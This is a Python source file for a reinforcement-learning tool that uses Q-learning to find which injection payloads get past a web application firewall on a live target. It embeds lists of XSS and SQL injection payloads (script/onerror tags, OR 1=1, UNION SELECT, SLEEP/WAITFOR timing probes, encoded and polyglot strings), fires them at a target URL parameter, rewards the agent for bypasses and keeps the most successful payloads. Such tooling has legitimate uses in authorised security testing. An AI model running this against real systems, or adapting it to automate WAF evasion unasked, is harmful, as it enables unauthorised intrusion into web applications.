"""
BBRAH Reinforcement Learning Payload Optimiser
Learns optimal payload families via Q‑learning against a live target.
Replaces the genetic algorithm with a smarter, adaptive agent.
"""

import asyncio
import random
import time
import uuid
from collections import defaultdict
from dataclasses import dataclass
from typing import Callable, Dict, List, Optional, Tuple

import httpx
import numpy as np

# ── Payload Families (groups of similar payloads) ─────────────────────────
FAMILIES = {
    "basic_xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
    ],
    "event_xss": [
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
    ],
    "sqli_classic": [
        "' OR '1'='1",
        "' UNION SELECT NULL--",
    ],
    "sqli_time": [
        "'; WAITFOR DELAY '0:0:5'--",
        "' AND SLEEP(5)--",
    ],
    "sqli_union": [
        "' UNION SELECT 1,2,3--",
        "' UNION SELECT NULL,NULL,NULL--",
    ],
    "encoded": [
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
        "%27%20OR%20%271%27%3D%271",
    ],
    "polyglot": [
        "';alert(1)//",
        "><svg onload=alert(1)>",
    ],
}

FAMILY_NAMES = list(FAMILIES.keys())


@dataclass
class QLearningConfig:
    """Configuration for the Q‑learning agent."""
    epsilon: float = 0.3          # exploration rate
    epsilon_decay: float = 0.995   # decay per step
    epsilon_min: float = 0.05
    alpha: float = 0.1            # learning rate
    gamma: float = 0.9            # discount factor
    steps_per_episode: int = 20
    total_episodes: int = 50


class RLBypassOptimiser:
    """
    Q‑learning agent that picks a payload family, sends a request,
    receives a reward from the live target, and learns which families
    are most likely to bypass the WAF.
    """

    def __init__(
        self,
        target_url: str,
        param: str,
        fitness_probe,            # LiveFitnessProbe instance
        config: QLearningConfig = None,
        families: Optional[Dict[str, List[str]]] = None,
    ):
        self.target_url = target_url
        self.param = param
        self.fitness_probe = fitness_probe
        self.config = config or QLearningConfig()
        self.families = families or FAMILIES
        self.family_names = list(self.families.keys())

        # Q‑table: state = 'initial' (for simplicity, one state)
        # actions = family names
        self.q_table: Dict[str, float] = defaultdict(float)
        self.epsilon = self.config.epsilon
        self.step_count = 0
        self.episode_rewards: List[float] = []
        self.best_payloads: List[Tuple[str, float]] = []   # (payload, score)

    def _choose_action(self) -> str:
        """Epsilon‑greedy action selection."""
        if random.random() < self.epsilon:
            return random.choice(self.family_names)
        else:
            # pick action with highest Q‑value
            vals = {a: self.q_table[a] for a in self.family_names}
            return max(vals, key=vals.get)

    def _get_payload(self, family: str) -> str:
        """Return a random payload from the chosen family."""
        choices = self.families[family]
        payload = random.choice(choices)
        return payload

    def _reward_from_fitness(self, score: float) -> float:
        """Map fitness score (0‑1) to reward (e.g., -1 for block, +1 for bypass)."""
        if score > 0.7:
            return 2.0
        elif score > 0.3:
            return 1.0
        elif score > 0.0:
            return 0.0
        else:
            return -1.0

    async def _evaluate(self, payload: str) -> float:
        """Send payload and get fitness score from the live probe."""
        # Inject nonce for uniqueness (as discussed earlier)
        nonce = uuid.uuid4().hex[:6]
        payload_with_nonce = f"{payload}/*{nonce}*/"
        
        # Ensure the probe has a way to store the last response text for nonce check
        if hasattr(self.fitness_probe, 'evaluate'):
            score = await self.fitness_probe.evaluate(payload_with_nonce)
        else:
            # Fallback if probe doesn't return score directly
            score = 0.0
            
        # Give small bonus if nonce was reflected (confirms our request)
        # This assumes the probe stores the last response text, or we modify the probe to do so
        if hasattr(self.fitness_probe, '_last_response_text'):
            if nonce in getattr(self.fitness_probe, '_last_response_text', ''):
                score = max(score, 0.5)
        return score

    async def run_episode(self) -> float:
        """Execute one episode (send payloads, update Q‑values)."""
        total_reward = 0.0
        for _ in range(self.config.steps_per_episode):
            # 1. Choose family
            action = self._choose_action()
            payload = self._get_payload(action)

            # 2. Send payload and get reward
            fitness = await self._evaluate(payload)
            reward = self._reward_from_fitness(fitness)
            total_reward += reward

            # 3. Update Q‑value (no next state, so target = reward)
            old_val = self.q_table[action]
            # Q‑learning update (simplified: no next state)
            current_max_q = max(self.q_table.values()) if self.q_table else 0
            self.q_table[action] = old_val + self.config.alpha * (reward + self.config.gamma * current_max_q - old_val)

            # 4. Track best payloads
            if fitness > 0.5:
                self.best_payloads.append((payload, fitness))
                self.best_payloads.sort(key=lambda x: x[1], reverse=True)
                self.best_payloads = self.best_payloads[:20]  # keep top 20

            # 5. Decay epsilon
            self.step_count += 1
            self.epsilon = max(self.config.epsilon_min, self.epsilon * self.config.epsilon_decay)

        self.episode_rewards.append(total_reward)
        return total_reward

    async def train(self, episodes: int = None) -> List[str]:
        """Run multiple episodes and return the top payloads found."""
        if episodes is None:
            episodes = self.config.total_episodes

        for ep in range(episodes):
            reward = await self.run_episode()
            if ep % 5 == 0:
                print(f"[RL] Episode {ep+1}/{episodes} | Epsilon={self.epsilon:.3f} | Total Reward={reward:.2f}")

        # Sort best payloads and return top 5
        unique_best = {}
        for payload, score in self.best_payloads:
            if payload not in unique_best or unique_best[payload] < score:
                unique_best[payload] = score
        top = sorted(unique_best.items(), key=lambda x: x[1], reverse=True)[:5]
        return [p for p, s in top]
